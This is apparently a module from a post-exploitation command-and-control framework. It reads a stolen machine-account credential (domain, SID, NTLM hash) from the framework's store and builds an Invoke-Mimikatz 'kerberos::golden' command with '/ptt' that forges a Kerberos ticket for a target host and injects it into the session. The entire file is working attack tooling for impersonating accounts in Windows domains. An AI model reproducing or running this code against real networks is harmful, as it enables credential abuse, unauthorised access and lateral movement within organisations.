from simaptic.server.common import helpers
from simaptic.server.core.db.base import SessionLocal
from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = dict(context.params)
        # if a credential ID is specified, try to parse
        cred_id = params["CredID"]
        if cred_id != "":
            with SessionLocal() as db:
                cred = context.main_menu.credentialsv2.get_by_id(db, cred_id)

                if not cred:
                    raise ModuleValidationException("CredID is invalid!")

                if not cred.username.endswith("$"):
                    raise ModuleValidationException(
                        "[!] please specify a machine account credential"
                    )
                if cred.domain != "":
                    params["domain"] = cred.domain
                    if cred.host != "":
                        params["target"] = str(cred.host) + "." + str(cred.domain)
                if cred.sid != "":
                    params["sid"] = cred.sid
                if cred.password != "":
                    params["rc4"] = cred.password

        # error checking
        if not helpers.validate_ntlm(params["rc4"]):
            raise ModuleValidationException("rc4/NTLM hash not specified")

        if params["target"] == "":
            raise ModuleValidationException("target not specified")

        if params["sid"] == "":
            raise ModuleValidationException("domain SID not specified")

        # build the golden ticket command
        script_end = "Invoke-Mimikatz -Command '\"kerberos::golden"

        for option, values in params.items():
            if (
                option.lower() != "agent"
                and option.lower() != "credid"
                and values
                and values != ""
            ):
                script_end += " /" + str(option) + ":" + str(values)

        script_end += " /ptt\"'"

        return context.finish(script_end)
